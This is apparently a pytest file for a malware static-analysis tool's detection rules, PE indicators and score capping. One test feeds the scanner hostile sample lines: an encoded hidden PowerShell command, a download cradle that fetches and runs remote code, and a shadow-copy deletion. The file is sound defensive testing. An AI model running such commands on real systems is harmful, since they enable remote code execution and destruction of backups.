from backend.static_analysis import CATEGORY_CAPS, evaluate, heuristic_score, rules_catalog, scan_text_rules

BASE_FEATS = {"file_size": 1000, "entropy": 5.0, "is_pe": 1, "num_sections": 3, "num_exec_sections": 1,
              "max_section_entropy": 6.0, "num_imports": 120, "num_exports": 0, "suspicious_string_count": 0,
              "url_ip_count": 0, "extension_mismatch": 0}


def pe_details(**kw):
    d = {"pe_parsed": True, "pe_error": None, "extension": "exe", "urls": [], "ips": [], "api_names": [],
         "section_flags": {"wx_sections": [], "packer_sections": [], "virtual_gap_sections": []},
         "pe_info": {"entry_point": 4096, "entry_point_section": ".text", "timestamp": 1700000000}}
    d.update(kw)
    return d


def codes(inds):
    return {i["code"] for i in inds}


def test_clean_pe_has_no_indicators():
    assert evaluate("pe", BASE_FEATS, pe_details(), "agent.exe", []) == []


def test_script_rules_detect_malicious_patterns():
    text = ("powershell -nop -w hidden -enc sqbfafgaiaaoae4azqb3ac0atwbiagoazqbjahqa\n"
            "iex (new-object net.webclient).downloadstring('http://x')\nvssadmin delete shadows /all\n").lower()
    found = {m["code"] for m in scan_text_rules(text, "script")}
    assert {"ps_encoded_command", "hidden_window", "download_cradle", "shadow_copy_delete"} <= found


def test_benign_script_has_no_matches():
    assert scan_text_rules("get-childitem c:\\logs | export-csv out.csv\nwrite-host 'done'", "script") == []


def test_long_base64_rule_only_for_text_modes():
    blob = "a" * 500
    assert "long_base64_blob" in {m["code"] for m in scan_text_rules(blob, "script")}
    assert "long_base64_blob" not in {m["code"] for m in scan_text_rules(blob, "pe")}


def test_evidence_is_short_and_sanitised():
    m = scan_text_rules("mimikatz\x00\x01 " + "x" * 200, "text")[0]
    assert m["code"] == "credential_tools" and len(m["evidence"]) <= 80


def test_injection_api_combination():
    d = pe_details(api_names=["virtualallocex", "writeprocessmemory", "createremotethread", "getprocaddress"])
    assert "api_injection_combo" in codes(evaluate("pe", BASE_FEATS, d, "a.exe", []))
    d = pe_details(api_names=["writeprocessmemory"])
    assert codes(evaluate("pe", BASE_FEATS, d, "a.exe", [])) == {"api_process_manipulation"}


def test_masquerading_indicators():
    feats = {**BASE_FEATS, "extension_mismatch": 1}
    assert {"extension_mismatch", "double_extension"} <= codes(evaluate("pe", feats, pe_details(), "invoice.pdf.exe", []))


def test_malformed_pe_indicator():
    inds = evaluate("pe", BASE_FEATS, pe_details(pe_parsed=False, pe_error="PEFormatError: bad"), "a.exe", [])
    assert codes(inds) == {"pe_parse_error"}


def test_category_caps_prevent_double_counting():
    feats = {**BASE_FEATS, "entropy": 7.9, "max_section_entropy": 7.9, "num_imports": 2}
    d = pe_details(section_flags={"wx_sections": ["UPX1"], "packer_sections": ["UPX0"], "virtual_gap_sections": ["UPX0"]},
                   pe_info={"entry_point": 8192, "entry_point_section": "UPX1", "timestamp": 1700000000})
    inds = evaluate("pe", feats, d, "a.exe", [])
    raw = sum(i["weight"] for i in inds if i["category"] == "Packing & obfuscation")
    score, by_cat = heuristic_score(inds)
    assert raw > CATEGORY_CAPS["Packing & obfuscation"]
    assert by_cat["Packing & obfuscation"] == CATEGORY_CAPS["Packing & obfuscation"] and score == 30


def test_context_indicator_has_no_weight():
    inds = evaluate("text", {**BASE_FEATS, "is_pe": 0}, {"extension": "ini", "urls": [], "ips": []}, "rtu.ini",
                    scan_text_rules("protocol=iec 60870-5-104\nmodbus=1", "text"))
    assert codes(inds) == {"ics_protocols"} and heuristic_score(inds)[0] == 0


def test_heuristic_score_clamped_to_100():
    inds = [{"category": c, "weight": 50} for c in CATEGORY_CAPS]
    assert heuristic_score(inds)[0] == 100


def test_rules_catalog_lists_every_rule():
    cat = rules_catalog()
    assert len(cat["rules"]) >= 40 and all(r["category"] in cat["category_caps"] for r in cat["rules"])
